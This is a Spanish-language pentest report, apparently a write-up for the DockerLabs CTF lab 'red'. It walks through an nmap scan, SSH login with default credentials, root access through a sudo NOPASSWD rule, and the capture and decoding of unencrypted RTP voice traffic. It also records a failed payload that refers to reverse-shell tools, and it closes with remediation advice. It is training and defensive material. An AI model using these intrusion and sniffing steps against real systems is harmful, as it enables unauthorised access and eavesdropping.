## Reporte de Pentest / Lab "red" (Central Teletonica)

| Campo | Detalle |
|---|---|
| **Auditor** | RT2 |
| **Fecha de inicio** | 2026-12-24 19:16:47 CST (-0600) |
| **Fecha de fin** | 2026-12-24 19:58:28 CST (-0600) |
| **Fecha de emisión** | 2026-12-24 19:58:28 CST (-0600) |
| **Objetivo** | 172.17.0.2 (contenedor Docker `red_container`, imagen `red:latest`) |
| **Alcance** | 172.17.0.2/32 — servicios TCP 22, 80 y tráfico UDP/10000 en `docker0` |
| **Metodología** | Reconocimiento → Enumeración → Análisis web → Acceso inicial → Escalada de privilegios → Intercepción de tráfico → Obtención de bandera |
| **Plataforma del auditor** | Kali Linux x86_64 (kernel 6.16.8), IP `172.17.0.1` (`docker0`) |
| **Herramientas** | Nmap 7.95, Python 3.13.9 (paramiko 4.0.0), OpenSSH client, FFmpeg 8.1.2, tcpdump |
| **Clasificación** | Laboratorio autorizado / CTF |

---

## 1. Resumen ejecutivo

El objetivo expone dos servicios TCP (SSH y HTTP) y genera tráfico VoIP sin cifrar hacia la interfaz `docker0`. El acceso inicial se obtiene por **credenciales débiles por defecto** en SSH (`phone:phone`), seguido de una **escalada inmediata a root** debido a una regla `NOPASSWD: ALL` en `/etc/sudoers`. Con privilegios de root se ejecuta el transmisor RTP y se captura el audio μ-law en UDP/10000, que confirma la temática telefónica del reto. Finalmente `/login.sh` valida las credenciales y entrega la bandera.

**Resultado:** `ROOT` obtenido (`uid=0(root)`) y bandera capturada: `ningun sistema es seguro`.

| ID | Hallazgo | Severidad |
|---|---|---|
| VULN-01 | Credenciales SSH débiles (`phone:phone`) | Crítica |
| VULN-02 | Escalada a root sin contraseña (`phone ALL=(ALL) NOPASSWD: ALL`) | Crítica |
| VULN-03 | Tráfico VoIP/RTP en claro hacia `docker0` (UDP/10000) | Media |
| VULN-04 | Exposición de pista/credencial en la página web | Baja (Info Leak) |

---

## 2. Fase pasiva: reconocimiento

```text
=======================================
       AUDITORÍA WEB POR: RT2
=======================================

[+] FASE PASIVA: Reconocimiento
[*] Objetivo: 172.17.0.2
[*] IP detectada: 172.17.0.2 (IPv4)
```

La dirección se obtiene del despliegue del laboratorio (`auto_deploy.sh` / `docker inspect`). El contenedor pertenece a la red `bridge` de Docker y es alcanzable desde el host `172.17.0.1`.

---

## 3. Fase activa: escaneo y enumeración de puertos

**Comando:** `nmap -sCV -p22,80 -T4 --reason -oN InfoPuertos.txt 172.17.0.2`
**Fecha:** 2026-12-24 19:16:47 CST

```text
[+] FASE ACTIVA: Escaneo de Puertos
[*] Escaneando puertos...
[*] Puertos abiertos: 22,80

[+] Enumeración de servicios
Starting Nmap 7.95 ( https://nmap.org ) at 2026-12-24 19:16 CST
Nmap scan report for 172.17.0.2
Host is up, received arp-response (0.000047s latency).

PORT   STATE SERVICE REASON         VERSION
22/tcp open  ssh     syn-ack ttl 64 OpenSSH 8.9p1 Ubuntu 3ubuntu0.18 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 ac:78:7d:bb:b3:6b:8a:e5:15:f2:b3:f7:94:ab:93:61 (ECDSA)
|_  256 05:05:5d:da:f2:61:4a:86:8b:68:a1:72:fa:70:67:39 (ED25519)
80/tcp open  http    syn-ack ttl 64 Apache httpd 2.4.52 ((Ubuntu))
|_http-title: Central Teletonica - Dockerlabs
|_http-server-header: Apache/2.4.52 (Ubuntu)
MAC Address: 02:42:AC:11:00:02 (Unknown)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Nmap done: 1 IP address (1 host up) scanned in 7.44 seconds
```

> **Nota metodológica:** el escaneo cubrió únicamente TCP. El servicio UDP/10000 (VoIP/RTP) se describe en la sección 7; `nmap -sU -p10000 172.17.0.2` reporta `closed` porque el contenedor **envía** paquetes hacia `172.17.0.1:10000` en lugar de escuchar en ese puerto.

---

## 4. Análisis del servicio web (80/tcp)

**Comando:** `curl -s -i http://172.17.0.2/`

```html
<title>Central Teletonica - Dockerlabs</title>
<h1>red ningunsistemaesseguro</h1>
<img src="red.png">
```

- Cabecera: `Apache/2.4.52 ((Ubuntu))`, `Content-Type: text/html`, `Content-Length: 472`.
- Recurso adicional: `/red.png` (PNG 1408x768, 1.652.395 bytes, `Last-Modified: Sun, 01 Nov 2026 06:30:18 GMT`).
- **Pista:** la temática es telefónica (Central Teletónica) y se filtra la cadena `ningunsistemaesseguro`, que luego coincide con las credenciales de `/login.sh`.
- `/robots.txt` → `404 Not Found`.

---

## 5. Intento fallido documentado (lecciones aprendidas)

Se probó un payload de desbordamiento de buffer sobre el puerto SSH con contenido PowerShell/Windows:

```text
$ bash ssh.sh
[*] Enviando payload a 172.17.0.2:22 (2130 bytes)...
(UNKNOWN) [172.17.0.2] 22 (ssh) open
SSH-2.0-OpenSSH_8.9p1 Ubuntu-3ubuntu0.18
Invalid SSH identification string.
```

**Causa del fallo:**
1. OpenSSH 8.9p1 exige un banner válido `SSH-2.0-...` y paquetes binarios del protocolo SSH; el texto plano se rechaza de inmediato. No existe RCE por banner en esta versión.
2. El payload (`nc.exe`, `C:\Windows\Temp\revshell.txt`, `bar_exp.exe`, `Test-Path`) está dirigido a **Windows**, mientras que el objetivo es **Ubuntu Linux**.

**Conclusión:** el vector no es un exploit de SSH sino una debilidad de configuración/credenciales.

---

## 6. Acceso inicial y escalada de privilegios (22/tcp)

### VULN-01 — Credenciales SSH débiles (Crítica)

El usuario del servicio telefónico del escenario es `phone`, con contraseña idéntica al nombre de usuario:

```bash
ssh phone@172.17.0.2
# password: phone
```

```text
uid=1000(phone) gid=1000(phone) groups=1000(phone)
```

### VULN-02 — Escalada de privilegios por sudo NOPASSWD (Crítica)

```bash
sudo -n id
```

```text
uid=0(root) gid=0(root) groups=0(root)
```

`/etc/sudoers` contiene `phone ALL=(ALL) NOPASSWD: ALL`, por lo que el cambio a root es directo:

```bash
sudo -i
```

**PoC automatizado:** `./ssh.sh` (en este mismo directorio) realiza conexión SSH, verifica `sudo -n id`, captura el RTP y ejecuta `/login.sh`.

---

## 7. Intercepción de tráfico VoIP/RTP (VULN-03, Media)

En `/home/phone` se encuentra `transmitir_voz.py`, que envía `audio_voip.raw` mediante **scapy** hacia `172.17.0.1:10000/udp` (interfaz `docker0`):

- Cabecera RTP de 12 bytes: `struct.pack("!BBHII", 128, PAYLOAD_TYPE=0, secuencia, timestamp, SSRC_ID=12345)`
- `PAYLOAD_TYPE = 0` → **PCMU (G.711 μ-law)**, 160 bytes por paquete, 8 kHz, ~20 ms/paquete (4,18 s totales).
- IP destino `172.17.0.1`, puerto `10000/udp`, puerto origen `5062`.

Al ejecutarlo como `phone` sin privilegios, scapy devuelve `[Errno 1] Operation not permitted`; al ejecutarlo con `sudo` (permitido por VULN-02) la transmisión se completa.

**Captura desde el host (`172.17.0.1`, UDP 10000):**

```text
[+] Captura RTP: 210 paquetes, 33600 bytes -> evidencia/rtp_captured.raw
[+] Audio decodificado (PCMU/ulaw) -> evidencia/audio_voip.wav
```

**Comando de decodificación:**

```bash
ffmpeg -y -f mulaw -ar 8000 -i rtp_captured.raw audio_voip.wav
# duration = 4.185375 s
```

> `rtp_captured.raw` **no es una imagen**: es audio μ-law crudo sin cabecera (por eso falla `kitten icat`). Para reproducirlo:
> ```bash
> ffplay -autoexit -f mulaw -ar 8000 -i rtp_captured.raw
> ffplay -autoexit audio_voip.wav      # o: vlc audio_voip.wav
> ```

**Transcripción del audio (Speech-to-Text):**

La voz se puede transcribir localmente con `faster-whisper` (modelo `small`, español). Como el WAV está a 8 kHz, se remuestrea a 16 kHz:

```bash
python3 - << 'PY'
import wave, numpy as np
from scipy.signal import resample_poly
with wave.open('audio_voip.wav','rb') as w:
    pcm = np.frombuffer(w.readframes(w.getnframes()), dtype='<i2')
up = resample_poly(pcm, 2, 1).astype('<i2')
with wave.open('/tmp/audio_16k.wav','wb') as o:
    o.setnchannels(1); o.setsampwidth(2); o.setframerate(16000)
    o.writeframes(up.tobytes())
PY

/tmp/opencode/venv/bin/python - << 'PY'
import wave, numpy as np
from faster_whisper import WhisperModel
with wave.open('/tmp/audio_16k.wav','rb') as w:
    audio = np.frombuffer(w.readframes(w.getnframes()), dtype='<i2').astype(np.float32)/32768.0
m = WhisperModel('small', device='cpu', compute_type='int8')
segs, _ = m.transcribe(audio, language='es', beam_size=5,
                       initial_prompt='Ningún sistema es seguro. Central Teletonica.')
for s in segs: print(f'[{s.start:.2f} -> {s.end:.2f}] {s.text}')
PY
```

**Resultado de la transcripción:**
```text
[0.00 -> 4.00]  Con este mensaje en ... labs Ningún sistema es seguro.
```

---

## 8. Validación y bandera

`/login.sh` compara usuario y contraseña con `ningunsistemaesseguro`:

```bash
printf 'ningunsistemaesseguro\nningunsistemaesseguro\n' | /login.sh
```

```text
==================================================
        SISTEMA DE ACCESO RESTRINGIDO
==================================================

[+] ¡ACCESO CONCEDIDO!
==================================================
tu bandera es ningun sistema es seguro
==================================================
```

**FLAG:** `ningun sistema es seguro`

---

## 9. Recomendaciones de remediación

| ID | Recomendación |
|---|---|
| VULN-01 | Deshabilitar autenticación por contraseña en SSH (`PasswordAuthentication no`), usar claves SSH y contraseñas largas/aleatorias. |
| VULN-02 | Aplicar principio de mínimo privilegio: eliminar `NOPASSWD: ALL` y limitar `sudo` a comandos específicos con contraseña. |
| VULN-03 | Cifrar el transporte VoIP con SRTP/TLS y segmentar la red `docker0` para evitar sniffing desde el host u otros contenedores. |
| VULN-04 | No publicar pistas ni credenciales en el servidor web; revisar `/var/www/html` antes del despliegue. |

---

## 10. Evidencias generadas y cronología

| Hora (CST) | Hito |
|---|---|
| 19:16:47 | Escaneo Nmap TCP (`InfoPuertos.txt`) |
| 19:16:55 | Fin del escaneo: puertos 22 y 80 |
| 19:52:00 | Análisis HTTP de `/` y `/red.png` |
| 19:52:05 | Intento fallido de payload SSH (`Invalid SSH identification string.`) |
| 19:55 | Acceso SSH `phone:phone` y `sudo -n id` → `uid=0(root)` |
| 19:56 | Comprobación UDP/10000 (`closed` sin transmisión activa) |
| 19:58 | PoC completo: captura RTP (210 paquetes), WAV decodificado y bandera |

**Archivos en `evidencia/`:**
- `InfoPuertos.txt` — salida de Nmap (en directorio padre).
- `ssh.sh` — script PoC reproducible (SSH + root + RTP + `/login.sh`).
- `rtp_captured.raw` — payload μ-law capturado (33.600 bytes).
- `audio_voip.wav` — audio decodificado (8 kHz, 4,18 s).
- `guia.md` — presente reporte.

---
*Reporte generado el 2026-12-24 19:58:28 CST (-0600) — Laboratorio autorizado DockerLabs "red".*
